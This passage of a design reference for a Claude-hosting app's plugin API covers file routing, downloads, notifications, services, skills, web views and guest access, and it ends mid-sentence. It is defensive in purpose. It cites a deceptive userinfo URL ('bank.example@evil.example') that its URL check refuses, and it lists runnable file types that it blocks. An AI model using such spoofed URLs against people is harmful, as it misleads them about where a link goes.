| processes | `ctx.processes.spawn(argv, {cwd})` → handle `pid`, `write(bytes)`, `end()`, `onData(bytes)`, `onStderr`, `onExit`, `kill` (long-running child, byte stdio, argv only; not a capability; §4 "Processes") |
| files | `ctx.files.onOpen(({path, tabId?}) => …)` → disposer (needs `contributes.openFile`), `ctx.files.open(path, {tabId?})` → `{via: 'plugin' \| 'builtin'}` (no declaration), `ctx.files.reveal(path)`, `ctx.files.openWithSystem(path)`, `ctx.files.trash(path)` (the system's file manager, default app and Trash; below), `ctx.files.download(path, {includeGitAndNodeModules?})` (a project file or folder as .zip to the browser view that clicked; below) |
| web view | `ctx.webview.navigate(panelId, urlOrAbsolutePath)`, `back`, `forward`, `reload`, `current` → `{url, title}`, `onNavigate` (webview panels only) |
| cli | `ctx.cli.register(name, (argv, {stdin, cwd}) => {stdout?, stderr?, code?})` for a command declared in `contributes.cli` |
| services | `ctx.services.available(name)` (host-local, same `serviceStatus` rule as a call, never cached, false for an unknown name) |
| sessions | `ctx.sessions.list({scope?})`, `onChange(fn, {scope?})` (`scope: 'all'`: every window's tabs as `SessionSummary`, status/tool/title/name/project only, needs `"access": { "sessions": "all-windows" }`), `send(tabId, text)` (this window, waiting-only, else queued), `open({cwd, prompt, focus})`, `openShell({cwd, focus})` (a plain shell tab), `focus(tabId)` (any window's tab), `close`, `rename`, `openFile` (this window's tabs; limits per plugin and window) |
| commands | `ctx.commands.register(id, fn)` |
| services | `ctx.services.provide(name, impl)`, `use(name)` → handle (async methods, `on(event, fn)` → disposer), `emit(name, event, data)`, `caller()` → the calling plugin's id or `undefined` |
| misc | `ctx.log`, `ctx.notify(text, {title?, sound?, action?})` → `{clicked}` (below), `ctx.openExternal(url)` (system browser; below) |

`sessions.open` adds the tab to the window unselected (it starts in `starting`, where a key meant for the tab the
person is typing in could answer Claude's trust dialog). `focus: true` selects it as well: main sends the window a
`tabs.select` right after `tabs.added`, only to the host's own window. It is for a click the person made that means
"go there" (the reviewer's New session). An older app ignores the option.

`sessions.openShell` opens a plain shell tab, the kind the person's "+" > shell opens (the files tree's "Open
terminal here"). Main reads only `cwd` and `focus`: no command, argv or env comes from the plugin, so the tab
manager starts the person's login shell (`shellArgv`) and nothing is typed into it. The cwd rule is
`sessions.open`'s (`resolveCwd`: realpath on both sides, inside the project folder, a symlink escape refused,
the folder itself by default), checked before the budget is spent; the budget is the same per-plugin
5 a minute, one `RateWindow` for both calls. The window is the calling host's own; `focus` works as for `open`.

`activate`'s return value is ignored; a plugin offers an API to others with `ctx.services`.

**Panel header** (`ctx.panels.header`, `ctx.panels.onAction`; `src/shared/panel-header.ts`). A plugin fills the
title bar of one of its own panels (html or webview): `meta`, muted plain text after the title (≤ 120 chars, an
ellipsis when it does not fit, the whole text as tooltip), and up to 3 `actions` `{id, icon, title, busy?, disabled?}`,
icon buttons before the panel's "…" menu, which stays last. `icon` is a core name (`refresh`, `add`, `search`,
`filter`, `settings`, `open-external`, `check`, `sort`, drawn in the window's stroke style) or a relative `.svg` path in
the plugin folder (the manifest `icon` rule; drawn as a mask over the header colour, served by `cc-plugin://`, which
checks containment). Ids are 1 to 40 of `[A-Za-z0-9._-]` and unique, titles ≤ 80; text is drawn as React text, never
HTML. One parse rule serves both sides: the host throws a TypeError at the call site, and main checks the request again
(`HostApi`, which never trusts a host) and refuses a panel the calling plugin does not declare. The header follows the
badge's path: main keeps it per project and panel key in the layout service's panel status and pushes it with the
`PanelInfo`; it is cleared when the plugin's ctx ends (the host sends `plugin.disposed` for a ctx that set one), when
the plugin reloads in place, and when the host stops. A click goes renderer → main (`panels.action`, the project is the
sender's) → the project's host (`panel.action` event) → that panel's `onAction` listeners, only for an action the
current header has that is neither busy nor disabled (the renderer drops those clicks too). A busy action's icon spins
(under `prefers-reduced-motion` it is dimmed instead).

**App-wide plugin storage** (`ctx.appStorage`, `ctx.appDataDir`; `src/main/plugins/app-storage.ts`).
`ctx.storage` has one writer, the project's host, and lives in `<data>/plugin-data/<projectId>/<pluginId>/`.
`ctx.appStorage` is the same API (`get`, `set`, `delete`, `keys`) plus `increment(key, by = 1)`, shared by
every project window, and **main owns it**: each window runs its own host, so a file the hosts wrote
themselves would have one writer per window and a read-modify-write (a usage cap counted from every
window) would lose updates. Main is one thread and every store method is synchronous, so calls from any
number of hosts apply one at a time in arrival order, each call is atomic and `increment` is the safe
counter. A `get` then a `set` is not atomic; there are no locks. The host only forwards through RPC
(`src/host/ctx/app-storage.ts`; the plugin id is checked against the host's own plugins). Data lives in
`<data>/plugin-data/_app/<pluginId>/storage.json` (`ctx.appDataDir` is that folder, created on first
read; `_app` can never be a project id). Writes go through `JsonFile` (tmp, fsync, rename: never a half
file), debounced by 300 ms from the first unsaved change and flushed at quit (`will-quit`); the in-memory
object is what every host reads meanwhile. So a crash or kill of main (not of a host, and not a normal
quit) can lose the last ~300 ms of changes, and the file is then the previous complete one. Keys and value
caps are `ctx.storage`'s (`src/shared/plugin-storage.ts`), except a value is capped at 1 MiB less 8 KiB so it
fits one RPC message. Like the per-project data, both folders stay after uninstall and after forgetting a
project (only a plugin's secrets are deleted), and a reinstall finds them again.

**Slots** (`ctx.panels.slots`, `ctx.slots`, `contributes.slots`; `src/shared/slots.ts`, design-next §2). A slot is a place in
one plugin's panel (or the app's top bar) where another plugin draws its own page: the Inbox places an `agenda` slot,
the Calendar fills it. The host plugin only places it, `ctx.panels.slots(panelId, [{ type, position: 'top' | 'bottom',
height, params? }] | null)` (at most 4; the type must be in that panel's manifest `slots`; `params` plain JSON of at
most 4 KiB that only the provider sees). The page is the provider's, isolated like a panel and talking only to the
provider's backend over a `MessagePort` main hands out per frame (`panel-ports.ts`); plugin code never runs in
another plugin's page, and the shell draws the frame (§4). The provider's backend hears a frame with
`ctx.slots.onOpen(type, (slot) => …)`; the page uses the panel SDK plus `ccPanel.slot` (`{ type, setHeight(px),
setWidth(px) }`; the width only in the top bar, renderer-side and capped to leave a drag gap, design-next §2 "App slots").
Known types: `agenda` (today's events, a compact strip), `sessions-strip` (an app slot type: the Claude sessions
of other windows, one line, drawn in the top bar) and `usage-meter` (an app slot type: the plan's usage from
`ctx.sessions.rateLimits`, drawn at the top bar's end before the gear). Main enforces: the call names a panel of the calling plugin,
never a host-supplied id; the type is in that panel's `slots` and is not an app slot type; heights are rounded and
clamped to 24-600, then to the provider's range; the provider is enabled in the project, declares the type and is the
project's pick; at most 8 frames per project (app frames first; an extra placement is not drawn and is logged once in
the host plugin's log). Placements follow the panel header's path: kept per project and panel in the layout service,
pushed with `PanelInfo` (frames carry no `params`), cleared when the host plugin's ctx ends, it reloads, or the host
stops. A provider reload gives its frames new ids (`onClose`, then `onOpen` in the new copy), a disabled provider
removes them, a hidden or collapsed host panel unmounts them.

**Which provider draws a slot type.** The project's enabled plugins that declare the type, through `selectProvider` as
providers of one reserved name, as `@open-file` does (`slotStatus` in `src/shared/services.ts`). The pick is stored in
`serviceProviders` under `@slot:<type>` (a plugin id or `@none`, which turns the type off for the project). One
candidate draws; several with no valid pick (a stale pick counts as none) draw nothing and the Plugins page shows a
"pick a provider" row; no candidate, no slot. A pick change needs no host restart: main re-sends the layout. Code that
walks `serviceProviders` as services skips every `@` key.

**Open file**: a Sessions panel file click (`ctx.sessions.openFile`, the `cockpit.sessions` panel's) goes to a plugin before core's own viewer
(`src/main/sessions/open-file.ts`). Which plugin: the plugins of the project's host that declare
`contributes.openFile`, run through `selectProvider` as providers of one reserved name (`selectOpenFile`,
`openFileStatus` in `src/shared/services.ts`, the rule the Plugins page shares). The pick is stored in
`serviceProviders` under the reserved key `@open-file` (a service name never starts with `@`, and `@slot:<type>` keys are reserved the same way, Slots above); its value is
a plugin id or `@builtin` for core's viewer, and changing it needs no host restart (main routes each click).
With one candidate it gets the clicks; with several and no valid pick (a stale pick counts as none) or with
`@builtin`, the built-in viewer opens. A plugin whose `openFile` says `whenPicked: true` is a candidate only while
the pick names it (Oleg, 2026-11-13: the editor's plain click, "make it configurable"): it is listed in "Plugin used
to open files", but with no pick it is left out, so it neither becomes the default nor makes the choice ambiguous
(the bundled editor declares it beside the Reviewer, which keeps the clicks until the project picks the Editor).
General, not a bundled-plugin case; the rule is `openFileCandidate` in `services.ts`. Main is the authority for what the plugin receives: the tab must
belong to the asking window's project and the file must be one main recorded for that tab (the checks
`openDiff` makes), the path is made relative to the project folder by main and a file outside the project
is never sent (the built-in viewer shows it): the real path decides, so a symlink out of the project is
outside and one in (macOS `/var` -> `/private/var`) is inside, and a deleted file resolves through its
nearest existing folder. The `tabId` is the one just checked, and checked again (tab, file, the project's
window) right before the delivery, since choosing the plugin awaits the host; a repeated click on the same file while the first is pending is dropped. The plugin's
`onOpen({ path, tabId })` listener is awaited for 1 s (a listener still running then counts as handled, so
one that awaits an overlay is fine); a throw or rejection of every listener, no listener, an inactive
plugin, or no ack from the host within 2 s falls back to the built-in viewer, so a click always shows
something. A plugin opens a project file the same way with `ctx.files.open(path, { tabId? })` (host API
`files.open`, `routeProjectFile`): main checks the path against the host's own project folder (relative, no
`..` segment, a regular file inside by its real path, else the call rejects), keeps `tabId` only when it is a
tab of that project (else drops it, so the listener's `tabId` is absent), then uses the same pick, delivery
and fallback as a click; the built-in viewer runs over the project folder (`openProjectFileDiff`), and the
call resolves `{ via: 'plugin' | 'builtin' }`. No manifest declaration; 20 calls per 10 s per plugin and window.

**Handing a project file to the system** (`ctx.files.reveal(path)`, `ctx.files.openWithSystem(path)`,
`ctx.files.trash(path)`, each `Promise<void>`; host API `files.reveal`, `files.openWithSystem`, `files.trash`;
`src/main/files/`). The file tree's right-click menu needs what a file manager offers, and the host cannot do it: its
env has no display or desktop session (`hostEnv`, as for `openExternal`), so `open`, `xdg-open` or `gio trash` from
`ctx.exec` fail on Linux, and the env stays narrow. Main does it with Electron's `shell` (`showItemInFolder`,
`openPath`, `trashItem`), reached only through the adapter `files/electron-shell.ts` (lambdas, so the e2e recorders
that replace the three `shell` members are seen). The caller is the asking host's scope, never a value in the
request. The path is checked twice by its real path (`resolveProjectEntry`): the whole path must resolve inside the
project folder and so must its parent folder, because what the system is handed is `<real parent>/<name>`, the
entry itself: a symlink is revealed and trashed as the link, never its target, and a link out of the project whose
child links back in cannot make main act outside. `''` names the project folder for `reveal` only.
`openWithSystem` refuses what a double click would run instead of open (`src/shared/runnable-files.ts`, one list for
every platform since a repo carries files of all of them, matched case-insensitively on the name the plugin gave
and on the real target's: macOS `.command` / `.tool` / `.terminal` / `.workflow` / `.action` / `.fileloc`, shell
scripts, Linux `.desktop` / `.AppImage`, the Windows program, script, installer and shortcut types including WSH's
`.js`, and `.jar`), plus folders, any file with an exec bit (not on Windows, where Node derives the bit), and any
path through a `.app` bundle. `trash` first asks the person in the project's window (`files/trash-dialog.ts`,
Cancel the default and the cancel button, the path relative to the project, control and bidi characters
stripped; in a test run `QueuedTrashConfirm` with the `answerTrash` / `trashDialogs` hooks), one dialog at a time
per window, closed when the host goes; after a yes the path is resolved again and must still be the same entry
(device and inode) before `trashItem`, since the dialog may stay up long enough for a swap. A no resolves main's
answer `{ trashed: false }`, which the host turns into a rejection named `AbortError`. Limits per plugin and window:
reveal 3 and openWithSystem 3 per 10 s (another app's window in front of the person, as with `openExternal`),
trash 10 a minute. There is no permanent delete. No manifest declaration.

**Downloads to the person's device** (`ctx.files.download(path, { includeGitAndNodeModules? })`, host API `files.download`;
`ccc download <path>`; design in `docs/design-download.md`, user docs in features.md). With web access, in server mode and
in a remote window the files are the server's and Reveal acts on the wrong screen, so main can hand a file, or a folder as
a `.zip` built by our own writer (`main/files/zip-writer.ts`, caps 2 GiB of file bytes and 20,000 entries), to a browser
view over a one-use per-view token on the gateway route `/d/<token>` (`main/files/downloads.ts`; design-web.md §6.1). The
plugin call works from a click (the host's origin view) inside the project, 10 per 60 s per plugin, and rejects with a
message the plugin shows when no browser view clicked ("a download needs a click in a browser view"), on the desktop page
("the file is already on this computer") or when a cap or limit refuses. `ccc download` (a core command, tab or window
token only, a reserved name) takes a path made absolute in the caller's folder, allows outside paths under the editor's
outside-file rule (one shared source, `src/shared/outside-paths.ts`, emitted to the editor host by `build:editor`; core
to plugin, never back) and offers it to every browser view of the window through `SharedAsks` with `hold`; the person's
click in an armed `DownloadDialog` takes it (first answer wins, Claude is not told which) and main then runs the Files
path. The `ccc` call waits at most 30 s for main's reply (a folder count may walk for 10 s).

**Opening a web page outside the app** (`ctx.openExternal(url)`, host API `openExternal`). Main is where a link
leaves the app: the plugin host's env is an allow-list (`hostEnv`, no `DISPLAY`, `WAYLAND_DISPLAY`, D-Bus or desktop
variables), so `xdg-open` from `ctx.exec` fails on Linux, and the env stays narrow rather than growing for this. The
host checks the shape (a non-empty string of at most 2048 characters, else a `TypeError`); main checks it all again
with the renderer's link rule (`src/shared/web-url.ts` `checkWebUrl`, also behind `app.openExternal`): http and
https only (no `file:`, `javascript:`, `data:` or app schemes), at most 2048 characters before and after
normalizing, and no userinfo (`https://bank.example@evil.example/` puts a trusted name in front of another host).
Then at most 3 opens per 10 s per plugin and window, the webview's `window.open` rate: a loop opening browser tabs
is the hardest flood for the person to clean up. A refused URL spends no budget. The normalized `href` goes to
`shell.openExternal` through a lambda (the e2e recorder replaces it). No manifest declaration. Pages (panels,
overlays) still cannot open links themselves; they post to their host, which calls this with a URL it chose.

**Notifications** (`ctx.notify(text, options?)`, host API `notify`; `src/shared/notify.ts`,
`src/main/notifications/`). Text is cut at 500 characters; at most 10 per minute per plugin and window
(`HostManager`), and only while the window is open (the host runs only then). One parse rule for the options
serves both sides, like the panel header: the host throws a TypeError at the call site and main checks the
request again: `title` plain text of 1 to 80 characters (control characters become spaces; default
`cc-cockpit: <pluginId>`), `sound` a boolean or a sound id of at most 1024 characters (`""` is `true`),
`action` `{ label }` of 1 to 40 characters; unknown keys are
ignored. A refused call spends no budget. The window is main's record of the host's, never one the request
names. Electron's `Notification` is only in `notifications/electron-notification.ts`; `notifier.ts` holds the
logic (a test run swaps in a recording backend the e2e clicks through test hooks).
- Sound: OS notification sounds are unreliable (most Linux daemons play none; macOS and Windows follow the
  person's per-app settings), so `sound: true` rings the app's own sound: main sends `notify.chime` with
  the picked sound's id to the project window and its renderer plays it (`renderer/notify/chime.ts`,
  `sound-player.ts`). The OS notification is then `silent`, so there are never two sounds. Main
  gates it (`ChimeGate`): the app setting "Notification sounds" (Settings › General ›
  Notifications; `app.json` › `notificationSounds`, default on, only `false` turns it off; read at each
  chime) and at most one chime per 5 s per window. Without `sound` the OS notification is made as before
  (the platform's default sound, if any). The chime ignores the OS's do-not-disturb mode; the setting is the
  way to silence it.
- Which sound: the app setting "Sound" (`app.json` › `notificationSound`) for `sound: true`. A plugin may
  instead pass a sound id the person picked in its own settings (a `"format": "sound"` field, §6), never a
  file: main (`NotifySounds`, notifier.ts) rings that id only when the app offers it now (a built-in, or a
  system id found in a fresh listing of the folders below, the same check as a pick in Settings), and
  otherwise rings the app's sound and logs it once per plugin and id (a stale id never silences a
  reminder, and a guessed path reaches nothing). The id is resolved before the gate, which then applies
  as for any chime: "Notification sounds" off silences a plugin's own sound too, and two plugins' sounds
  in one window within 5 s are one chime. The stored value is an id
  (`src/shared/notify-sound.ts`), never a path: `builtin:<name>` is a tone the renderer makes with WebAudio
  from a few sine or triangle partials with an exponential fade (`renderer/notify/tones.ts`: Chime, the
  default, Bell, Ping, Soft pop, Two-tone, Marimba; each under 1 s, no file, nothing fetched);
  `system:<root index>:<relative path>` is a file under one of main's fixed OS sound folders
  (`main/notifications/system-sounds.ts`): Linux `/usr/share/sounds` (freedesktop's `stereo` files listed
  first) and `~/.local/share/sounds`, macOS `/System/Library/Sounds` and `~/Library/Sounds`, Windows
  `%WINDIR%\Media`. The listing takes regular files with an audio extension (`.oga .ogg .wav .aiff .aif .mp3
  .flac`), non-empty and at most 2 MiB, at most four folder levels deep (a symlinked folder is not
  entered), no dot files, at most 300 in all; a symlinked file counts only when its realpath stays inside
  the root's, so a link to a private file is never readable. Names are the file stem, with the folder (and
  then the extension) when two clash. A damaged or unknown stored id reads as the Chime. Main never trusts
  the stored id or one a page sends: a pick (`settings.notificationSoundSet`) and every bytes request
  (`notify.soundData`, project windows only) list the folders again and act only on an id in that fresh
  listing; the read opens the listed realpath and checks it is still the same regular file (device,
  inode, size cap). The page decodes the bytes (`decodeAudioData`; AIFF, which Chromium does not read, by
  `renderer/notify/aiff.ts` for uncompressed AIFF and AIFF-C), and a file that is gone, refused or
  undecodable rings the Chime instead, logged once per id. Settings lists Built-in, then a group per
  folder, a "▶ Play" button that plays the picked sound at once (not throttled; a double click plays
  once), both disabled while "Notification sounds" is off.
- Action: with `action` the call waits. Main resolves `{ clicked: true }` on a click on the notification
  or on its button (`click` or `action`: macOS and Windows show the button, Linux's libnotify path offers
  only the click), `{ clicked: false }` on `close` or `failed`, after 10 minutes (main then closes it, so
  a stale one cannot be clicked into nothing; bounded because Electron's `close` "is not guaranteed"), or
  when the plugin's ctx or its host process ends. A notification with an action is `timeoutType: 'never'`
  (Linux, Windows) so it stays up until answered: with the default the pop-up expires in seconds and the
  OS reports that as closed. Main keeps the native object referenced while waiting (Electron drops a
  collected Notification's click handler). The host waits for main's answer at most 30 s longer than
  main's bound; its ctx's dispose resolves the call `{ clicked: false }` at once (not a rejection, so a
  `void ctx.notify(...)` cannot become an unhandled rejection at a reload) and sends `plugin.disposed`, on
  which main closes that plugin's waiting notifications (`NoticeWaits`, one per host process; a stop, a
  crash or the window closing closes all of them). Main does not focus the window on a click; the plugin
  decides what a click does (`ctx.openExternal`, with its own limit). Without an action the call resolves
  `{ clicked: false }` once shown, as `ctx.notify(text)` always did.
- Server mode (design-web.md §9.9): no OS notification. `notifier.ts` `PageNoticeBackend` behind the same
  `Notifier`, so `wait` and the action work unchanged: main sends `notices.show` to the browser views of
  the plugin's window (`ViewRegistry.toBrowserViews`, never the hidden page; `ccc notify` naming no
  project goes to every window's, one naming a project with no open window or a folder with no project
  record nowhere), plain text with the same cuts (the body cut at 500 characters, `ccc
  notify`'s too). Main keeps at most 20 per window (and 20 app-wide) until each is clicked, dismissed or
  timed out (`NOTIFY_ACTION_WAIT_MS`, a notice nobody waits on too), replays them to a browser that joins
  (`ready`'s `notices`), and past the cap ends the oldest as dismissed, one nobody waits on first; one
  nobody waits on (`ccc notify` has no rate limit) never ends a waited one and is not shown instead. The action button or ✕ in any view ends it for all (`notices.click` / `notices.dismiss`,
  `adapted`: from a browser view of a server only, for a notice of the window main bound the view to,
  never an id of another window's). The chime (`notify.chime`, `adapted`) goes to the same browser views
  only; a background tab's title counts unseen notices. The text is never logged (it carries mail
  subjects).

**Plugin services**: one plugin offers a named API, others in the same project call it and listen to
its events (`src/host/services.ts`, `src/shared/services.ts`). All plugins of a project run in one
host and one JS realm with no isolation, so this is a contract, not a security boundary; calls are
dispatched inside the host with no round trip to main.
- The provider calls `ctx.services.provide('triage', { classify })` (only names in its own `provides`;
  an object of functions, no `on`, `then`, `constructor`, `__proto__`, `prototype` or `_` names) and
  `ctx.services.emit('triage', 'rulesChanged', data)` (only the selected provider). The consumer
  calls `ctx.services.use('triage')` (only names in its own `uses`), then `await triage.classify(...)`
  and `triage.on('rulesChanged', fn)`.
- Resolved on every call, never cached in the handle: a host restart, dev reload or provider error
  replaces or removes providers, and a handle keeps working across them. A call made while the
  provider activates (or reloads) waits for that activation; two plugins awaiting each other during
  `activate`, or an `activate` reaching itself again through active providers' methods, fail at once
  with a cycle error instead of timing out. The host follows the call chain with AsyncLocalStorage
  (an activate frame, then a frame per provider method); a frame counts only while its activate or
  method runs, and event listeners run outside the emitter's chain. A handle of a released copy of
  the consumer can no longer call or subscribe.
- Arguments, results and event data are copied with `structuredClone` in the host: plain data only (a
  function or symbol throws, and so does shared memory, which a clone would share; a class instance arrives as a
  plain object). A provider's throw reaches the
  consumer as a new `Error` with the same message and name. No core timeout on calls.
- Which provider: the only one, or the project's pick (`serviceProviders` in the project record, set on
  the Plugins page; a change restarts the project's host). Zero providers, several with no valid pick
  (a stale pick counts as none) or a major-version mismatch make calls fail with a clear error and the
  Plugins page warn on the consumer. `selectProvider` and `serviceStatus` (`src/shared/services.ts`)
  are the one rule, used by the host and by main over the same set of specs, so warnings and errors
  agree. Main decides the specs and the picks; the host only applies them.
- Collectors (0.9.7, for Inbox): a plugin that wants every provider's answer, not the picked one,
  lists the name in `services.collects` (a subset of `uses`) and calls `ctx.services.useAll(name)`.
  `providers()` lists every enabled plugin that provides the name at the collector's major and has
  called `provide` (read fresh each call), each with a handle bound to that plugin; `on` hears every
  provider's events with the sender's id; `onChange` fires (once per turn) when the set changes. The
  app is the registry: a new source joins by providing the name, with no change to the collector.
  A name only collectors use has no pick and no pick problem on the Plugins page (`collectedOnly` in
  `serviceStatus`); a provider of the name at another major than the collector's is a `collected-major`
  problem on the collector ("Gmail provides inbox-feed 1, Inbox reads 2: update Gmail"), since `useAll`
  skips it and its items would be silently absent. An emit no `use` consumer misses is not logged as dropped. `services` is
  strict in the manifest schema, so an app before 0.9.7 refuses a manifest with `collects`.
- `ctx.services.caller()`, inside a provider's method, is the id of the plugin whose call it serves, for per-caller
  counts or caps. The registry takes it from the calling plugin's own `ctx` (the AsyncLocalStorage frame it
  pushes for each provider method), never from an argument, so a caller cannot name another plugin; it holds in
  what the method awaits or starts while the call runs, the innermost caller wins (A calls B, B calls C: C sees
  B), and it is `undefined` in `activate`, in event listeners, outside a call and after the call returned. Not a
  security boundary (one JS realm); it guards against honest mistakes. A service call reaches no limits: no rate,
  size or time cap, since it never leaves the host; a provider that must protect itself counts its callers.
- `ctx.services.provider(name)` is the plugin id a call on `name` would reach now, or `null` (the same `selectProvider` over the host's specs and picks, never cached, no round trip); it throws for a name not in `uses` and for one in `collects` (the pick does not apply to a collector, and null would read as "no provider" while several answer). Sources check an `inbox-item` overlay's `opener` against the picked `reviewer` with it.

**Panel side**: a small `panel.js` SDK (`post`, `onMessage`, `theme`) that also installs the component stylesheet (§4 Panels). Panels have no direct
API; everything goes through their own plugin backend, so the plugin decides what its panel may do.

**Skills**: a plugin brings Claude skills with `contributes.skills`. Main keeps a generated tree
`<data>/claude-plugins/`, rebuilt at start and whenever the plugin set changes (temp dir, then
renamed per child, so a starting tab never sees half a tree): `core/` (Claude plugin
`cc-cockpit`, whose skill maps the `ccc guide` topics) and one `<pluginId>/` per enabled plugin
with skills (Claude plugin `ccc-<id with dots as dashes>`, a hash added to a later id when two
map to one name). A Claude tab starts with `--plugin-dir` for `core` and each skill plugin
enabled in its project (`claudeArgv`, read at every spawn; restore waits for the first build).
Running sessions keep what they started with; new tabs and restarts see changes. The
`SKILL.md` front matter is read by a strict parser of our own (`src/main/plugins/skill-files.ts`):
exactly `name: <id>` and a one-line plain-string `description` (at most 1024 chars); any other
key (`allowed-tools`, `model`, `hooks`) refuses the plugin, since those change what Claude may
do. Copy limits per plugin: 50 files, 50 folders, 1000 directory entries (dot ones too), 1 MiB, 8 folders deep, regular files only (dot entries skipped, never copied), no `SKILL.md` (any case) below the top one, re-checked
while copied.

**Telling Claude about the app**: `ccc guide [topic]` (topics: overview, cli, plugins, api, panels, style, settings-secrets, dev-loop, webview, types) prints docs bundled into the CLI (Vite
`?raw` imports; works with the app closed), and `ccc hook SessionStart` prints one line before
delivering the event ("You are inside cc-cockpit; run `ccc guide` …"), produced locally so it
cannot fail the hook. Two ways in, so one failing does not leave Claude blind. Drift tests tie
the guide to `USAGE`, the host `ctx` members and the core skill.

**Web view**: a panel with `"kind": "webview"` is a `WebContentsView` main lays over the panel's
bounds (`src/main/webview/`; `electron-webview.ts` is the only file that creates it). Hardened
like url overlays (no preload, sandbox, in-memory partition `webview-<project>-<plugin>`,
permissions denied, downloads cancelled, WebRTC limited), but http(s) navigation stays in the
view. The shell draws a toolbar (back, forward, reload, URL, open in system browser) and a
placeholder; the renderer reports the placeholder's bounds and visibility, main moves the view
and hides it while the panel is hidden or covered (palette, menus, dialogs, settings, overlay
stack, splitter drag). Local files are served read-only through the privileged `cc-preview`
scheme, registered on the view's own session: a token maps to the file's folder; no traversal,
symlink escape or dot-files, 50 MiB per response and 100 MiB of unread responses per session
(then a 503), a CSP with no network and `Referrer-Policy: no-referrer`, and a folder of `/`, home, an ancestor of home, one with a dot-folder anywhere on
its real path, `~/Library` (except cloud-storage folders), a mount point or a temp root is
refused. `ctx.webview.navigate` file targets follow the same rules: dot-files and files inside any
dot-folder (`~/.ssh`, a project's `.git`) or `~/Library` (except `CloudStorage` and `Mobile
Documents`) are refused. Navigate is capped at 60 per minute
per plugin and 32 folder tokens per view; sub-frames may navigate anywhere except `file:` and
other views' tokens. Chords with
Cmd/Ctrl/Alt typed into a view are forwarded to the app.

**Guests** (design-guests.md §6, §16.1, §16.5). A guest the owner invited (web access, read-only or write) sees a plugin
only when the owner shows it: `app.json › pluginGuestAccess[id]` (`hidden` | `shown`) with a per-project override in
the project record (absent = use global), hidden by default, bundled plugins included; stored and read live by
`PluginGuestAccessStore` (`main/settings/plugin-guest-access.ts`, the `PluginGuestAccessService` of
`main/ipc/guest-deps.ts`), dropped on uninstall like the plugin's caps. One resolver, `guestVisibility` /
`guestPort` in `src/shared/guest-access.ts`, serves main and the Plugins page (`PluginView.guestAccess`), and the page's
"what it exposes" text is generic (`src/shared/guest-exposure.ts`, from `aware` and the port kind; no manifest text, no
case for a `cockpit.*` id). Showing is a widening: owner views only, a desktop host's browser may only hide (D-11). A
plugin that declares `access.sessions: 'all-windows'` and is not aware is `blocked`, never shown (its pages could show
another project); that keeps `cockpit.sessions` from guests.
- **Manifest**: top-level `"guests": { "aware": true }` (strict inside; older apps ignore it) says "my host checks
  `access`". For a plugin that is not aware, a read guest's ports are **one-way** (D-17): main sets
  `PanelPortPayload.oneWay` from `guestPort`, pages still get the host's posts, and `PortRelay` drops what the page
  sends, logged once per (plugin, view); a write guest's ports are full (a write guest has the owner's shell anyway).
  Main cannot enforce "nothing that changes state" inside a plugin; it enforces the one-way port.
- **What the host learns** comes from main's port tag, never the page: `ViewAccess = 'owner' | 'read' | 'write'`;
  `ctx.panels.onMessage` and `onAction` listeners get `from: { view, access }`; `SlotInstance.access` and
  `PageTabInstance.access` (fixed for the frame's life); `ctx.views.access(view)` and `ctx.views.onChange` (views known
  from port tags host-wide, gone when a view's last port closes; replayed to a new listener) for posting owner-only data
  per view with `ctx.panels.post(id, msg, { view })` instead of broadcasting. A role switch reconnects the guest's page
  as a new view, so a view's access never changes. Page side, `ccPanel.view.access` is a hint for hiding buttons only.
- **What a plugin cannot do**: widen what a guest sees. A tab a plugin opens for a guest's click follows the normal
  scope (D-27), the origin-view hint is never a check, and presence is not given to plugins in v1.
- **Bundled plugins** adopt it through the public API only: Files and Editor declare `aware` (read guests: no rename,
  trash, upload, download, save, quick chat or Ask Claude; all guests confined to the project realpath for files, LSP and
  outside paths), Usage is unchanged and hidden by default (shown, it shows the account's spend), Sessions stays blocked.

**Bundled plugins**: `PluginSource` has a third kind, `bundled`, for plugins shipped in the app
resources (`plugins/browser`, `plugins/reviewer`, `plugins/editor`, `plugins/files`, `plugins/sessions`, `extraResources`). They are indexed from an allowlist
(`BUNDLED_PLUGINS`) at every start, never copied, cannot be uninstalled (only disabled) and update with the app.
They use only the public plugin API, with no privilege beyond being shipped; a third party can build the same under its own id.
`build:browser`, `build:reviewer` and `build:editor` (deterministic, a unit test rebuilds and compares bytes) produce the
committed output; the plugins' own `node:test` tests run with `npm run test:plugins`.

*Reserved ids*: an id starting with `cockpit.` (case-insensitive, `isReservedPluginId`) is accepted only for a plugin
loaded from the bundled root: the load path checks that the id is a `BUNDLED_PLUGINS` entry and the folder's realpath is
`<bundledRoot>/<dir>`, so a symlink into it, a linked folder or a hand-edited `plugins.json` entry is refused at load
(shown as refused in Settings > Plugins). Link, folder/git install, marketplace install and the marketplace index tools
refuse it up front. Bundling happens through app releases. The template ids are `example.hello` (`plugins/hello`) and
`example.plugin` (`examples/plugin`). A user's old linked `cockpit.reviewer` / `cockpit.editor` record is dropped at start
with a log line; the bundled copy wins and project enablement and settings keyed by the id carry over.

*App-wide off*: each bundled plugin has "Off in all projects" (app setting `disabledBundled`). Off app-wide wins over the
project record, and main refuses enabling it per project meanwhile. Third-party plugins are per project only.

*Replacing*: no new mechanism. Another plugin providing `editor` / `reviewer` appears in the services provider pick, and
another `openFile` plugin in "Plugin used to open files" (the bundled editor is one too, with `whenPicked`, so it
takes clicks only once picked). A bundled plugin has no priority in `selectProvider`; turning it
off (project or app-wide) leaves the other as the only provider.
The index entry (not the manifest) may set `enabledByDefault`; the project record keeps
`disabledPlugins` so a default-on plugin can be switched off. The built-in browser
(`cockpit.browser`) has a webview panel, an app setting `home`, `ccc browser open|url|reload`
and a skill. The reviewer (`cockpit.reviewer`) opens a changed file as a diff in a two-way html overlay (CodeMirror 6 with
`@codemirror/merge`), takes notes on selections and one comment per file. A file review is an overlay of the type `file`: the app's toolbar gives it
Discuss with Claude (the reviewer answers `onDiscuss` with the review text; a note is optional, New session selects
its tab) and the editor's Edit button (opens the file's tab and closes the overlay); its
`reviewer` service also takes a plain text from another plugin
(`annotate`: a ticket, a mail), as text or as allow-list-sanitized HTML with image assets, for notes in the same overlay (`prepare` shows that
overlay at once with a loader while the caller still fetches, and the annotate of the same key fills it); its design is in `plugins/reviewer/docs/design.md`.

*The Original view's frame (reviewer feature `original`, app 0.13.0), a trust boundary inside a plugin page.* A mail's
own HTML and CSS (annotate's `originals`) is shown as its sender made it, so the allow-list sanitizer cannot be the wall
there: it would strip the styling the view is for. The wall is the frame. The reviewer page (itself
`sandbox="allow-scripts allow-popups"` as an overlay, under `pluginCsp`) draws each original in
